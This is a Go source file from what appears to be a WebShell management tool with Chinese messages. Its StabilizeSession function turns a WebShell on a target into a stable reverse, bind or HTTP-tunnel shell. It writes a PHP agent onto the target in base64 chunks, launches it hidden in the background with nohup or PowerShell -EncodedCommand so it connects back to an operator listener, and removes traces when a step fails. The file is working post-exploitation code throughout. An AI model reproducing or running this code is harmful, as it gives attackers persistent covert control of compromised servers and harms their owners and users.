package api

import (
	"encoding/base64"
	"errors"
	"fmt"
	"net"
	"net/url"
	"path"
	"strconv"
	"strings"
	"time"

	"logos/internal/generator"
	"logos/internal/model"
	"logos/internal/store"
)

func validHostArg(h string) bool {
	h = strings.TrimSpace(h)
	if h == "" || len(h) > 255 {
		return false
	}
	for _, r := range h {
		ok := (r >= 'a' && r <= 'z') || (r >= 'A' && r <= 'Z') || (r >= '0' && r <= '9')
		if !ok && r != '.' && r != '-' && r != '_' && r != ':' && r != '[' && r != ']' {
			return false
		}
	}
	return true
}

func winQuote(s string) string {
	return `"` + strings.ReplaceAll(s, `"`, `\"`) + `"`
}

// psEncodedCommand base64-encodes a PowerShell script as UTF-16LE so it can be
// passed via -EncodedCommand without cmd.exe quoting problems.
func psEncodedCommand(script string) string {
	buf := make([]byte, 0, len(script)*2+2)
	for _, r := range script {
		if r <= 0xFFFF {
			buf = append(buf, byte(r), byte(r>>8))
		} else {
			r -= 0x10000
			hi := 0xD800 + (r >> 10)
			lo := 0xDC00 + (r & 0x3FF)
			buf = append(buf, byte(hi), byte(hi>>8), byte(lo), byte(lo>>8))
		}
	}
	return base64.StdEncoding.EncodeToString(buf)
}

func normalizeDialHost(raw string) string {
	raw = strings.TrimSpace(raw)
	if raw == "" {
		return ""
	}
	if strings.Contains(raw, "://") {
		if u, err := url.Parse(raw); err == nil {
			return strings.Trim(u.Hostname(), "[]")
		}
	}
	if h, _, err := net.SplitHostPort(raw); err == nil {
		return strings.Trim(h, "[]")
	}
	if i := strings.LastIndex(raw, ":"); i > 0 && !strings.Contains(raw[:i], ":") {
		if _, err := strconv.Atoi(raw[i+1:]); err == nil {
			return raw[:i]
		}
	}
	return strings.Trim(raw, "[]")
}

// deriveHTTPStableURL returns the public URL of the deployed single-port
// agent. By default it mirrors the WebShell URL directory + script filename;
// callers can override it for custom web root mappings.
func deriveHTTPStableURL(sessionURL, fileName, override string) (string, error) {
	override = strings.TrimSpace(override)
	if override != "" {
		u, perr := url.Parse(override)
		if perr != nil || (u.Scheme != "http" && u.Scheme != "https") || u.Host == "" {
			return "", errors.New("访问地址需为 http(s)://host[:port]/path.php")
		}
		return override, nil
	}
	u, perr := url.Parse(strings.TrimSpace(sessionURL))
	if perr != nil || (u.Scheme != "http" && u.Scheme != "https") || u.Host == "" {
		return "", errors.New("无法从当前 WebShell URL 推导访问地址")
	}
	dirPath := path.Dir(u.Path)
	if dirPath == "." || dirPath == "/" {
		dirPath = ""
	}
	return u.Scheme + "://" + u.Host + dirPath + "/" + fileName, nil
}

func hostOfURL(raw string) string {
	u, err := url.Parse(strings.TrimSpace(raw))
	if err != nil {
		return ""
	}
	return u.Hostname()
}

// StabilizeSession converts an exec-capable WebShell into a stable reverse or
// bind shell: it writes a tunnel.php-style PHP agent via the command channel,
// launches it with the target PHP CLI and registers the resulting connection
// as a new session (kind reverse / bind) while keeping the source WebShell.
func (c *Core) StabilizeSession(req model.StabilizeRequest) (model.StabilizeResult, error) {
	sess, err := c.getSession(strings.TrimSpace(req.SessionID))
	if err != nil {
		return model.StabilizeResult{}, err
	}
	if sess.Kind != "webshell" {
		return model.StabilizeResult{}, errors.New("仅 WebShell 会话支持转为稳定 Shell")
	}
	mode := strings.ToLower(strings.TrimSpace(req.Mode))
	if mode == "" {
		mode = "reverse"
	}
	if mode != "reverse" && mode != "bind" && mode != "http" {
		return model.StabilizeResult{}, fmt.Errorf("不稳定的转换模式 %q（可选 reverse / bind / http）", req.Mode)
	}
	port := req.Port
	host := strings.TrimSpace(req.Host)
	if mode != "http" {
		if port < 1 || port > 65535 {
			return model.StabilizeResult{}, errors.New("端口必须在 1-65535 之间")
		}
		if mode == "reverse" {
			if host == "" {
				return model.StabilizeResult{}, errors.New("反向回连需要填写目标可访问的回连地址")
			}
			if !validHostArg(host) {
				return model.StabilizeResult{}, fmt.Errorf("回连地址含非法字符: %q", host)
			}
		} else {
			if host == "" {
				host = "127.0.0.1"
			}
			if !validHostArg(host) {
				return model.StabilizeResult{}, fmt.Errorf("监听地址含非法字符: %q", host)
			}
		}
	}
	timeoutSec := req.TimeoutSec
	if timeoutSec <= 0 {
		timeoutSec = 12
	}
	if timeoutSec > 60 {
		timeoutSec = 60
	}
	cols, rows := req.Cols, req.Rows
	if cols < 20 || cols > 500 {
		cols = 100
	}
	if rows < 5 || rows > 200 {
		rows = 30
	}

	res := model.StabilizeResult{Mode: mode, Source: sess, Steps: []model.UpgradeStep{}}
	steps := res.Steps
	addStep := func(stage, title string, ok bool, detail string, start time.Time) {
		step := model.UpgradeStep{
			Stage: stage, Title: title, Detail: detail, OK: ok, LatencyMs: time.Since(start).Milliseconds(),
		}
		steps = append(steps, step)
		c.emit("session", "stable-step", title, ok, map[string]any{
			"sessionId": sess.ID,
			"step":      step,
		})
	}

	var (
		osName      string
		dir         string
		fileName    string
		filePath    string
		tempPath    string
		written     bool
		launched    bool
		launchedPID int
		tunnelID    string
		connID      string
		scriptPath  string
		phpPath     string
		httpToken   string
		httpURL     string
		bindToken   string
	)

	const cmdTimeout = 30 * time.Second
	run := func(command string) (string, error) {
		cl, ctx, cancel, cerr := c.newPayloadClient(sess, cmdTimeout)
		if cerr != nil {
			return "", cerr
		}
		defer cancel()
		r, xerr := cl.Exec(ctx, command)
		if xerr != nil {
			return "", xerr
		}
		return r.Stdout, nil
	}

	cleanup := func() string {
		var notes []string
		if launched {
			if osName == "windows" {
				if launchedPID > 0 {
					_, _ = run(`powershell -NoP -Command "Stop-Process -Id ` + strconv.Itoa(launchedPID) + ` -Force -ErrorAction SilentlyContinue"`)
					notes = append(notes, "已结束代理进程")
				}
			} else if filePath != "" {
				if launchedPID > 0 {
					_, _ = run("kill " + strconv.Itoa(launchedPID) + " 2>/dev/null; true")
					notes = append(notes, "已结束代理进程")
				} else {
					_, _ = run("pkill -f -- " + shellSingleQuote(filePath) + " 2>/dev/null; true")
					notes = append(notes, "已尝试结束代理进程")
				}
			}
		}
		if tunnelID != "" {
			if derr := c.DeleteTunnel(tunnelID); derr == nil {
				notes = append(notes, "已移除回连监听")
			}
		}
		if connID != "" {
			_ = c.tunnels.CloseConn(connID)
			notes = append(notes, "已关闭稳定连接")
		}
		if written && filePath != "" {
			if osName == "windows" {
				_, _ = run(`powershell -NoP -Command "Remove-Item -LiteralPath '` + powershellQuote(filePath) + `' -Force -ErrorAction SilentlyContinue"`)
			} else {
				_, _ = run("rm -f -- " + shellSingleQuote(filePath))
			}
			notes = append(notes, "已删除目标侧代理脚本")
		}
		if httpToken != "" && osName != "windows" {
			trim := httpToken
			if len(trim) > 16 {
				trim = trim[:16]
			}
			_, _ = run("rm -rf -- " + shellSingleQuote("/tmp/lgs_h_"+trim) + " 2>/dev/null; true")
		}
		if len(notes) == 0 {
			return ""
		}
		return strings.Join(notes, "；")
	}

	fail := func(stage, title, detail string, start time.Time) (model.StabilizeResult, error) {
		addStep(stage, title, false, detail, start)
		cstart := time.Now()
		if cd := cleanup(); cd != "" {
			addStep("cleanup", "清理现场", true, cd, cstart)
		}
		res.OK = false
		res.Source = sess
		res.Steps = steps
		res.Message = title + "：" + detail
		c.auditEvent("human", "session.stabilize", sess.ID, fmt.Sprintf("%s 转稳定 Shell（%s）失败：%s", sess.Name, mode, res.Message), false, nil)
		c.emit("session", "stabilize", fmt.Sprintf("%s 转稳定 Shell 失败：%s", sess.Name, res.Message), false, map[string]any{
			"sessionId": sess.ID,
			"mode":      mode,
		})
		return res, nil
	}

	// 1) command channel probe
	start := time.Now()
	nonce := "LGS_STB_" + randomHex(5)
	out, err := run("echo " + nonce)
	if err != nil {
		return fail("probe", "探测命令通道", err.Error(), start)
	}
	if !strings.Contains(out, nonce) {
		return fail("probe", "探测命令通道", "命令输出未回显 nonce，响应: "+truncateRunes(strings.TrimSpace(out), 120), start)
	}
	addStep("probe", "探测命令通道", true, fmt.Sprintf("echo → nonce 回显 · %d ms", time.Since(start).Milliseconds()), start)

	// 2) environment + PHP CLI
	start = time.Now()
	osOut, err := run("uname -s 2>/dev/null || echo Windows")
	if err != nil {
		return fail("env", "探测目标环境", err.Error(), start)
	}
	low := strings.ToLower(osOut)
	switch {
	case strings.Contains(low, "linux"), strings.Contains(low, "darwin"), strings.Contains(low, "bsd"):
		osName = "linux"
	case strings.Contains(low, "windows"), strings.Contains(low, "mingw"), strings.Contains(low, "msys"):
		osName = "windows"
	default:
		return fail("env", "探测目标环境", "无法识别目标系统: "+truncateRunes(strings.TrimSpace(osOut), 80), start)
	}
	cwdCmd := "pwd"
	phpCmd := "command -v php 2>/dev/null || command -v php8 2>/dev/null || command -v php7 2>/dev/null || true"
	if osName == "windows" {
		cwdCmd = "cd"
		phpCmd = "where php 2>nul"
	}
	cwdOut, err := run(cwdCmd)
	if err != nil {
		return fail("env", "探测目标环境", err.Error(), start)
	}
	cwd := strings.TrimSpace(firstLine(cwdOut))
	if cwd == "" {
		cwd = "."
	}
	dir = strings.TrimSpace(req.TargetDir)
	if dir == "" {
		dir = cwd
	}
	phpOut, err := run(phpCmd)
	if err != nil {
		return fail("env", "检测 PHP CLI", "检测 php 命令行失败: "+err.Error(), start)
	}
	phpPath = strings.TrimSpace(firstLine(phpOut))
	if phpPath == "" {
		return fail("env", "检测 PHP CLI", "目标缺少 php 命令行，无法启动 tunnel.php 代理（需要目标可执行 PHP CLI）", start)
	}
	addStep("env", "探测目标环境", true, fmt.Sprintf("%s · cwd %s · PHP CLI %s", map[string]string{"linux": "Linux", "windows": "Windows"}[osName], cwd, phpPath), start)

	// 3) filename + agent generation
	start = time.Now()
	fileName = strings.TrimSpace(req.Filename)
	if fileName == "" {
		h := randomHex(3)
		if h == "" {
			return fail("generate", "生成稳定 Shell 代理", "生成随机文件名失败", start)
		}
		fileName = "tunnel_" + h + ".php"
	} else {
		if !strings.HasSuffix(strings.ToLower(fileName), ".php") {
			fileName += ".php"
		}
		if !upgradeFileRe.MatchString(fileName) {
			return fail("generate", "生成稳定 Shell 代理", "文件名无效：仅允许字母、数字、点、下划线和连字符，且不能包含路径", start)
		}
	}
	var code, sha string
	var size int
	agentDesc := "tunnel.php 式代理"
	if mode == "http" {
		httpToken = randomHex(16)
		code, sha, size = generator.HTTPAgent(httpToken)
		agentDesc = "HTTP 单端口代理（复用 Web 端口）"
	} else {
		code, sha, size = generator.StableAgent()
	}
	addStep("generate", "生成 "+fileName, true, fmt.Sprintf("%s · %d bytes · sha256 %s…", agentDesc, size, sha[:minInt(12, len(sha))]), start)

	// 4) write via command channel
	start = time.Now()
	filePath = joinTargetDir(dir, fileName, osName)
	if osName == "windows" {
		chk := `powershell -NoP -Command "if(Test-Path -LiteralPath '` + powershellQuote(filePath) + `'){'EXISTS'}else{'MISSING'}"`
		out, err = run(chk)
		if err != nil {
			return fail("write", "分块写入代理", "检查目标文件失败: "+err.Error(), start)
		}
		if strings.Contains(out, "EXISTS") {
			return fail("write", "分块写入代理", "目标文件已存在，拒绝覆盖: "+filePath, start)
		}
		parent := ""
		if i := strings.LastIndexAny(filePath, `\/`); i > 0 {
			parent = filePath[:i]
		} else if i == 0 {
			parent = filePath[:1]
		}
		if parent != "" {
			if _, err = run(`powershell -NoP -Command "New-Item -ItemType Directory -Force -Path '` + powershellQuote(parent) + `' | Out-Null"`); err != nil {
				return fail("write", "分块写入代理", "创建目标目录失败: "+err.Error(), start)
			}
		}
	} else {
		q := shellSingleQuote(filePath)
		chk := "if [ -e " + q + " ]; then echo EXISTS; else echo MISSING; fi"
		out, err = run(chk)
		if err != nil {
			return fail("write", "分块写入代理", "检查目标文件失败: "+err.Error(), start)
		}
		if strings.Contains(out, "EXISTS") {
			return fail("write", "分块写入代理", "目标文件已存在，拒绝覆盖: "+filePath, start)
		}
		if _, err = run("mkdir -p -- " + shellSingleQuote(dir) + " 2>/dev/null; true"); err != nil {
			return fail("write", "分块写入代理", "创建目标目录失败: "+err.Error(), start)
		}
		if out, err = run("command -v base64 >/dev/null 2>&1 && echo OK || echo NO"); err != nil {
			return fail("write", "分块写入代理", err.Error(), start)
		} else if !strings.Contains(out, "OK") {
			return fail("write", "分块写入代理", "目标缺少 base64 命令，无法经命令通道写入", start)
		}
	}

	b64 := base64.StdEncoding.EncodeToString([]byte(code))
	const chunkSize = 600
	chunks := 0
	if osName == "windows" {
		tempPath = filePath + ".lgsb64"
		first := true
		for len(b64) > 0 {
			n := chunkSize
			if len(b64) < n {
				n = len(b64)
			}
			ch := b64[:n]
			b64 = b64[n:]
			var cmd string
			if first {
				cmd = `powershell -NoP -Command "[IO.File]::WriteAllText('` + powershellQuote(tempPath) + `','` + ch + `')"`
				first = false
			} else {
				cmd = `powershell -NoP -Command "[IO.File]::AppendAllText('` + powershellQuote(tempPath) + `','` + ch + `')"`
			}
			if _, err = run(cmd); err != nil {
				return fail("write", "分块写入代理", fmt.Sprintf("第 %d 块写入失败: %v", chunks+1, err), start)
			}
			chunks++
		}
		if chunks == 0 {
			if _, err = run(`powershell -NoP -Command "[IO.File]::WriteAllText('` + powershellQuote(tempPath) + `','')"`); err != nil {
				return fail("write", "分块写入代理", err.Error(), start)
			}
		}
		decodeCmd := `powershell -NoP -Command "$b=[Convert]::FromBase64String([IO.File]::ReadAllText('` + powershellQuote(tempPath) + `')); [IO.File]::WriteAllBytes('` + powershellQuote(filePath) + `',$b); Remove-Item -LiteralPath '` + powershellQuote(tempPath) + `' -Force"`
		if _, err = run(decodeCmd); err != nil {
			return fail("write", "分块写入代理", "解码写入失败: "+err.Error(), start)
		}
	} else {
		tempPath = filePath + ".lgsb64"
		first := true
		for len(b64) > 0 {
			n := chunkSize
			if len(b64) < n {
				n = len(b64)
			}
			ch := b64[:n]
			b64 = b64[n:]
			redir := ">"
			if !first {
				redir = ">>"
			}
			first = false
			cmd := "printf '%s' '" + ch + "' " + redir + " " + shellSingleQuote(tempPath)
			if _, err = run(cmd); err != nil {
				return fail("write", "分块写入代理", fmt.Sprintf("第 %d 块写入失败: %v", chunks+1, err), start)
			}
			chunks++
		}
		if chunks == 0 {
			if _, err = run(": > " + shellSingleQuote(tempPath)); err != nil {
				return fail("write", "分块写入代理", err.Error(), start)
			}
		}
		decodeCmd := "base64 -d < " + shellSingleQuote(tempPath) + " > " + shellSingleQuote(filePath) + " 2>/dev/null; rm -f -- " + shellSingleQuote(tempPath)
		if _, err = run(decodeCmd); err != nil {
			return fail("write", "分块写入代理", "解码写入失败: "+err.Error(), start)
		}
	}
	written = true
	scriptPath = filePath
	addStep("write", "分块写入代理", true, fmt.Sprintf("%s（%d 块）· 经命令通道", filePath, chunks), start)

	// 5) read-back size verification
	start = time.Now()
	var sizeOut string
	if osName == "windows" {
		sizeOut, err = run(`powershell -NoP -Command "(Get-Item -LiteralPath '` + powershellQuote(filePath) + `').Length"`)
	} else {
		sizeOut, err = run("wc -c < " + shellSingleQuote(filePath))
	}
	if err != nil {
		return fail("verify", "回读校验", "读取文件大小失败: "+err.Error(), start)
	}
	sizeN, perr := parseLeadingInt(sizeOut)
	if perr != nil || sizeN != int64(size) {
		return fail("verify", "回读校验", fmt.Sprintf("文件长度不符：期望 %d bytes，目标回读 %q", size, truncateRunes(strings.TrimSpace(sizeOut), 80)), start)
	}
	addStep("verify", "回读校验", true, fmt.Sprintf("读取 %d bytes · 与生成内容一致", sizeN), start)

	// 6) create listener (reverse) before launching agent
	if mode == "reverse" {
		start = time.Now()
		listenAddr := fmt.Sprintf("0.0.0.0:%d", port)
		t, cerr := c.CreateTunnel(model.TunnelRequest{
			Name:       fmt.Sprintf("稳定 Shell 监听 :%d", port),
			Kind:       "listen",
			SessionID:  sess.ID,
			ListenAddr: listenAddr,
		})
		if cerr != nil {
			return fail("listen", "启动回连监听", cerr.Error(), start)
		}
		tunnelID = t.ID
		if serr := c.StartTunnel(t.ID); serr != nil {
			return fail("listen", "启动回连监听", serr.Error(), start)
		}
		addStep("listen", "启动回连监听", true, fmt.Sprintf("0.0.0.0:%d · 等待目标回连", port), start)
	}

	// 7) launch the agent in the background
	start = time.Now()
	var launch string
	if mode == "http" {
		if osName == "windows" {
			ps := fmt.Sprintf("$ErrorActionPreference='Stop';$p=Start-Process -FilePath '%s' -ArgumentList @('%s','--worker','%d','%d') -WindowStyle Hidden -PassThru;Write-Output ('LGS_PID=' + $p.Id)",
				powershellQuote(phpPath), powershellQuote(`"`+filePath+`"`), cols, rows)
			launch = "powershell -NoP -EncodedCommand " + psEncodedCommand(ps)
		} else {
			launch = fmt.Sprintf("nohup %s %s --worker %d %d >/dev/null 2>&1 </dev/null & echo LGS_PID=$!",
				shellSingleQuote(phpPath), shellSingleQuote(filePath), cols, rows)
		}
	} else {
		modeArg := "--reverse"
		if mode == "bind" {
			modeArg = "--bind"
		}
		if mode == "bind" {
			bindToken = randomHex(8)
		}
		if osName == "windows" {
			// Start-Process uses ShellExecute and detaches stdio, so the WebShell
			// HTTP response is not held open by the long-lived agent process.
			args := fmt.Sprintf("'%s','%s','%s','%s','--cols','%d','--rows','%d'",
				powershellQuote(`"`+filePath+`"`), modeArg, host, strconv.Itoa(port), cols, rows)
			if bindToken != "" {
				args += fmt.Sprintf(",'--token','%s'", bindToken)
			}
			ps := fmt.Sprintf("$ErrorActionPreference='Stop';$p=Start-Process -FilePath '%s' -ArgumentList @(%s) -WindowStyle Hidden -PassThru;Write-Output ('LGS_PID=' + $p.Id)",
				powershellQuote(phpPath), args)
			launch = "powershell -NoP -EncodedCommand " + psEncodedCommand(ps)
		} else {
			extra := ""
			if bindToken != "" {
				extra = " --token " + shellSingleQuote(bindToken)
			}
			launch = fmt.Sprintf("nohup %s %s %s %s %d --cols %d --rows %d%s >/dev/null 2>&1 </dev/null & echo LGS_PID=$!",
				shellSingleQuote(phpPath), shellSingleQuote(filePath), modeArg, shellSingleQuote(host), port, cols, rows, extra)
		}
	}
	out, err = run(launch)
	if err != nil {
		return fail("launch", "后台启动代理", err.Error(), start)
	}
	if pidIdx := strings.Index(out, "LGS_PID="); pidIdx >= 0 {
		rest := strings.TrimSpace(out[pidIdx+len("LGS_PID="):])
		fields := strings.Fields(rest)
		if len(fields) > 0 {
			if pid, perr := strconv.Atoi(fields[0]); perr == nil {
				launchedPID = pid
			}
		}
	}
	if launchedPID <= 0 {
		return fail("launch", "后台启动代理", "启动命令未返回进程号，输出: "+truncateRunes(strings.TrimSpace(out), 160), start)
	}
	launched = true
	targetDesc := fmt.Sprintf("--reverse %s:%d", host, port)
	if mode == "bind" {
		targetDesc = fmt.Sprintf("--bind %s:%d", host, port)
	} else if mode == "http" {
		targetDesc = "--worker（HTTP 单端口通道）"
	}
	addStep("launch", "后台启动代理", true, phpPath+" "+filePath+" "+targetDesc, start)

	// 8) wait for the stable connection
	start = time.Now()
	deadline := time.Now().Add(time.Duration(timeoutSec) * time.Second)
	var stable model.Session
	found := false
	switch mode {
	case "reverse":
		for time.Now().Before(deadline) {
			for _, cand := range c.ListSessions() {
				if cand.Kind != "reverse" || cand.State != "online" {
					continue
				}
				if cand.Extra == nil {
					continue
				}
				if cand.Extra["originSessionId"] == sess.ID && cand.CreatedAt >= start.Add(-2*time.Second).UnixMilli() {
					stable = cand
					found = true
					break
				}
			}
			if found {
				break
			}
			time.Sleep(180 * time.Millisecond)
		}
		if !found {
			return fail("connect", "等待目标回连", fmt.Sprintf("在 %d 秒内未收到回连，请检查回连地址 %s 是否可达、目标防火墙与 PHP CLI 是否允许出站", timeoutSec, host), start)
		}
		addStep("connect", "等待目标回连", true, fmt.Sprintf("%s 已接入 · 端口 %d", stable.URL, port), start)

	case "bind":
		dialHost := normalizeDialHost(req.ConnectHost)
		if dialHost == "" {
			dialHost = hostOfURL(sess.URL)
		}
		if dialHost == "" || dialHost == "localhost" {
			dialHost = "127.0.0.1"
		}
		targetAddr := net.JoinHostPort(dialHost, strconv.Itoa(port))
		lastErr := ""
		for time.Now().Before(deadline) {
			cid, derr := c.tunnels.DialConn(targetAddr, 2*time.Second, bindToken)
			if derr == nil {
				connID = cid
				break
			}
			lastErr = derr.Error()
			time.Sleep(250 * time.Millisecond)
		}
		if connID == "" {
			return fail("connect", "连接正向监听端口", fmt.Sprintf("无法连接到 %s：%s", targetAddr, truncateRunes(lastErr, 180)), start)
		}
		// onTunnelNotify registers the bind session synchronously; double check.
		for time.Now().Before(deadline) {
			for _, cand := range c.ListSessions() {
				if cand.Kind != "bind" || cand.Extra == nil {
					continue
				}
				if cand.Extra["connId"] == connID {
					stable = cand
					found = true
					break
				}
			}
			if found {
				break
			}
			time.Sleep(120 * time.Millisecond)
		}
		if !found {
			return fail("connect", "连接正向监听端口", "已建立连接但累会话登记失败", start)
		}
		addStep("connect", "连接正向监听端口", true, fmt.Sprintf("%s 已连接 · 端口 %d", targetAddr, port), start)

	case "http":
		endpoint, eerr := deriveHTTPStableURL(sess.URL, fileName, req.PublicURL)
		if eerr != nil {
			return fail("connect", "推导 Web 访问地址", eerr.Error()+"；请在高级选项填写访问地址", start)
		}
		httpURL = endpoint
		lastErr := ""
		for time.Now().Before(deadline) {
			if perr := pingHTTPStable(httpURL, httpToken, 2*time.Second); perr == nil {
				lastErr = ""
				break
			}
			lastErr = "HTTP 握手失败"
			time.Sleep(220 * time.Millisecond)
		}
		if lastErr != "" {
			// Run one diagnostic ping so the failure detail carries the server's response.
			detail := "worker 未就绪"
			if diag := pingHTTPStable(httpURL, httpToken, 2*time.Second); diag != nil {
				detail = diag.Error()
			}
			return fail("connect", "HTTP 通道握手", fmt.Sprintf("无法通过 Web 端口访问 %s：%s（确认脚本位于 Web 可访问目录；如目录映射不同请在高级选项填写访问地址）", httpURL, truncateRunes(detail, 160)), start)
		}
		addStep("connect", "HTTP 通道握手", true, fmt.Sprintf("%s · 复用现有 Web 端口", httpURL), start)
		connID = "h" + randomHex(4)
		sessionID := "rev-" + connID
		now := time.Now().UnixMilli()
		newSess := model.Session{
			ID:           sessionID,
			Name:         hostOfURL(httpURL) + " 正连 · HTTP",
			URL:          httpURL,
			Lang:         "shell",
			Kind:         "bind",
			Payload:      "bind",
			Encode:       "raw",
			Group:        sess.Group,
			State:        "online",
			Capabilities: []string{"exec", "pty", "file"},
			CreatedAt:    now,
			UpdatedAt:    now,
			Extra: map[string]string{
				"connId":          connID,
				"shellType":       "bind",
				"stableMode":      "http",
				"transport":       "http",
				"agentProto":      "3",
				"fileEnabled":     "1",
				"originSessionId": sess.ID,
				"scriptPath":      filePath,
				"remote":          httpURL,
			},
		}
		c.dataMu.Lock()
		err = c.putSession(newSess)
		c.dataMu.Unlock()
		if err != nil {
			return fail("connect", "登记 HTTP 通道会话", err.Error(), start)
		}
		hc := newHTTPStableConn(c, connID, sessionID, httpURL, httpToken)
		c.httpMu.Lock()
		c.httpConns[connID] = hc
		c.httpMu.Unlock()
		go hc.run()
		stable = newSess
		found = true
	}
	_ = found

	// 9) annotate stable session
	start = time.Now()
	c.dataMu.Lock()
	cur, gerr := c.getSession(stable.ID)
	if gerr == nil {
		if cur.Extra == nil {
			cur.Extra = map[string]string{}
		}
		shellType := mode
		if mode == "http" {
			shellType = "bind"
			cur.Extra["transport"] = "http"
		}
		cur.Extra["shellType"] = shellType
		cur.Extra["stableMode"] = mode
		cur.Extra["agentProto"] = "3"
		if cur.Extra["fileEnabled"] == "" {
			cur.Extra["fileEnabled"] = "1"
		}
		cur.Extra["originSessionId"] = sess.ID
		if scriptPath != "" {
			cur.Extra["scriptPath"] = scriptPath
		}
		cur.Capabilities = stableCapsWithFiles(cur.Capabilities, cur.Extra["fileEnabled"] == "1")
		cur.State = "online"
		cur.UpdatedAt = time.Now().UnixMilli()
		if perr := c.putSession(cur); perr == nil {
			stable = cur
		}
	}
	c.dataMu.Unlock()
	typeLabels := map[string]string{"reverse": "反向 Shell", "bind": "正向 Shell", "http": "正向 Shell · HTTP"}
	addStep("register", "登记稳定会话", true, fmt.Sprintf("%s · 类型 %s", stable.Name, typeLabels[mode]), start)

	res.OK = true
	res.Session = stable
	res.Source = sess
	res.TunnelID = tunnelID
	res.ScriptPath = scriptPath
	res.Steps = steps
	res.Message = "已转换为稳定 Shell"
	if mode == "http" {
		res.Message = "已转换为稳定 Shell（复用 Web 端口）"
	}
	modeShort := map[string]string{"reverse": "反向", "bind": "正向", "http": "正向（HTTP）"}[mode]
	c.auditEvent("human", "session.stabilize", sess.ID, fmt.Sprintf("%s 转稳定 Shell（%s）成功 → %s", sess.Name, mode, stable.Name), true, nil)
	c.emit("session", "stabilize", fmt.Sprintf("%s 已转为稳定 Shell（%s）", sess.Name, modeShort), true, map[string]any{
		"sessionId":  sess.ID,
		"stableId":   stable.ID,
		"mode":       mode,
		"scriptPath": scriptPath,
	})
	return res, nil
}

// ResizeSession asks a stable-shell agent to resize its PTY. Older agents
// (agentProto below 2) are ignored so their shell stdin never receives the
// in-band control frame.
func (c *Core) ResizeSession(sessionID string, cols, rows int) error {
	sess, err := c.getSession(strings.TrimSpace(sessionID))
	if err != nil {
		return err
	}
	if sess.Kind != "reverse" && sess.Kind != "bind" {
		return errors.New("仅稳定 Shell 支持调整终端尺寸")
	}
	if cols < 20 || cols > 500 || rows < 5 || rows > 200 {
		return errors.New("终端尺寸超出范围")
	}
	if sess.Extra == nil {
		return nil
	}
	connID := sess.Extra["connId"]
	if connID == "" {
		return errors.New("reverse session has no active connection")
	}
	if sess.Extra["transport"] == "http" {
		hc := c.getHTTPStableConn(connID)
		if hc == nil {
			c.markSessionOffline(sess.ID, connID)
			return errors.New("稳定 Shell 连接已断开")
		}
		if err := hc.Resize(cols, rows); err != nil {
			if isStaleConnErr(err) {
				c.markSessionOffline(sess.ID, connID)
				return errors.New("稳定 Shell 连接已断开")
			}
			return err
		}
		return nil
	}
	if stableAgentProto(sess) < 2 {
		return nil
	}
	if err := c.tunnels.WriteConn(connID, fmt.Sprintf("\x00LGSRESIZE:%d,%d\n", cols, rows)); err != nil {
		if isStaleConnErr(err) {
			c.markSessionOffline(sess.ID, connID)
			return errors.New("稳定 Shell 连接已断开")
		}
		return err
	}
	return nil
}

var _ = store.ColSessions
